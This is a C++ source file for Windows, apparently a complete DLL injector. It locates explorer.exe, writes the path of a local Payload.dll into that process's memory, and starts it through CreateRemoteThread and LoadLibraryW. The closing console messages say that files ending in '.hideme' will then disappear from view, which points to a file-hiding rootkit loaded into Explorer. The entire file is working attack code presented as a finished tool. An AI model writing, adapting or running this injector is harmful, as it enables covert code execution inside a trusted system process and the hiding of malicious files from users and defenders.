#include <Windows.h>
#include <TlHelp32.h>
#include <iostream>
#include <filesystem>

DWORD GetProcessIdByName(const wchar_t* processName) {
    DWORD pid = 0;
    PROCESSENTRY32W pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32W);

    std::wcout << L"[+] Taking a snapshot of running processes..." << std::endl;

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        std::wcerr << L"[-] Failed to create process snapshot." << std::endl;
        return 0;
    }

    if (Process32FirstW(hSnapshot, &pe32)) {
        do {
            if (_wcsicmp(pe32.szExeFile, processName) == 0) {
                pid = pe32.th32ProcessID;
                std::wcout << L"[+] Found target process: " << processName << L" with PID " << pid << std::endl;
                break;
            }
        } while (Process32NextW(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);

    if (pid == 0) {
        std::wcerr << L"[-] Could not find process: " << processName << std::endl;
    }

    return pid;
}

int main() {
    const wchar_t* targetProcess = L"explorer.exe";

    std::wcout << L"[+] Searching for " << targetProcess << L" process..." << std::endl;
    DWORD pid = GetProcessIdByName(targetProcess);
    if (pid == 0) {
        return 1;
    }

    // Path to DLL to inject
    std::wstring dllPath = std::filesystem::current_path().wstring() + L"\\Payload.dll";
    std::wcout << L"[+] DLL path resolved to: " << dllPath << std::endl;

    // Check DLL file exists
    if (!std::filesystem::exists(dllPath)) {
        std::wcerr << L"[-] Payload DLL not found at: " << dllPath << std::endl;
        return 1;
    }
    std::wcout << L"[+] Verified DLL exists." << std::endl;

    HANDLE hProcess = OpenProcess(
        PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
        FALSE, pid);
    if (!hProcess) {
        std::wcerr << L"[-] Failed to open target process. Error: " << GetLastError() << std::endl;
        return 1;
    }
    std::wcout << L"[+] Opened target process handle." << std::endl;

    // Allocate memory for DLL path in target
    SIZE_T dllPathSize = (dllPath.length() + 1) * sizeof(wchar_t);
    LPVOID remoteMem = VirtualAllocEx(hProcess, nullptr, dllPathSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remoteMem) {
        std::wcerr << L"[-] Failed to allocate memory in target process. Error: " << GetLastError() << std::endl;
        CloseHandle(hProcess);
        return 1;
    }
    std::wcout << L"[+] Allocated memory in target process." << std::endl;

    // Write DLL path to target memory
    if (!WriteProcessMemory(hProcess, remoteMem, dllPath.c_str(), dllPathSize, nullptr)) {
        std::wcerr << L"[-] Failed to write DLL path to target process. Error: " << GetLastError() << std::endl;
        VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }
    std::wcout << L"[+] Wrote DLL path to target process memory." << std::endl;

    // Get LoadLibraryW address from kernel32.dll
    HMODULE hKernel32 = GetModuleHandleW(L"kernel32.dll");
    if (!hKernel32) {
        std::wcerr << L"[-] Failed to get kernel32.dll module handle." << std::endl;
        VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }
    std::wcout << L"[+] Retrieved kernel32.dll module handle." << std::endl;

    FARPROC loadLibraryAddr = GetProcAddress(hKernel32, "LoadLibraryW");
    if (!loadLibraryAddr) {
        std::wcerr << L"[-] Failed to get LoadLibraryW address." << std::endl;
        VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }
    std::wcout << L"[+] Got LoadLibraryW address." << std::endl;

    // Create remote thread in target process to load DLL
    std::wcout << L"[+] Creating remote thread to load DLL..." << std::endl;
    HANDLE hThread = CreateRemoteThread(hProcess, nullptr, 0,
        (LPTHREAD_START_ROUTINE)loadLibraryAddr, remoteMem, 0, nullptr);

    if (!hThread) {
        std::wcerr << L"[-] Failed to create remote thread. Error: " << GetLastError() << std::endl;
        VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }

    std::wcout << L"[+] Waiting for remote thread to complete..." << std::endl;
    WaitForSingleObject(hThread, INFINITE);

    // Cleanup
    VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE);
    CloseHandle(hThread);
    CloseHandle(hProcess);

    std::wcout << L"[+] DLL injected successfully into process ID " << pid << L"." << std::endl;
    std::wcout << L"[*] Note: You will NOT see the *.hideme file after injection." << std::endl;
    std::wcout << L"[*] To reset this behavior, please restart explorer.exe by stopping and starting it again." << std::endl;

    return 0;
}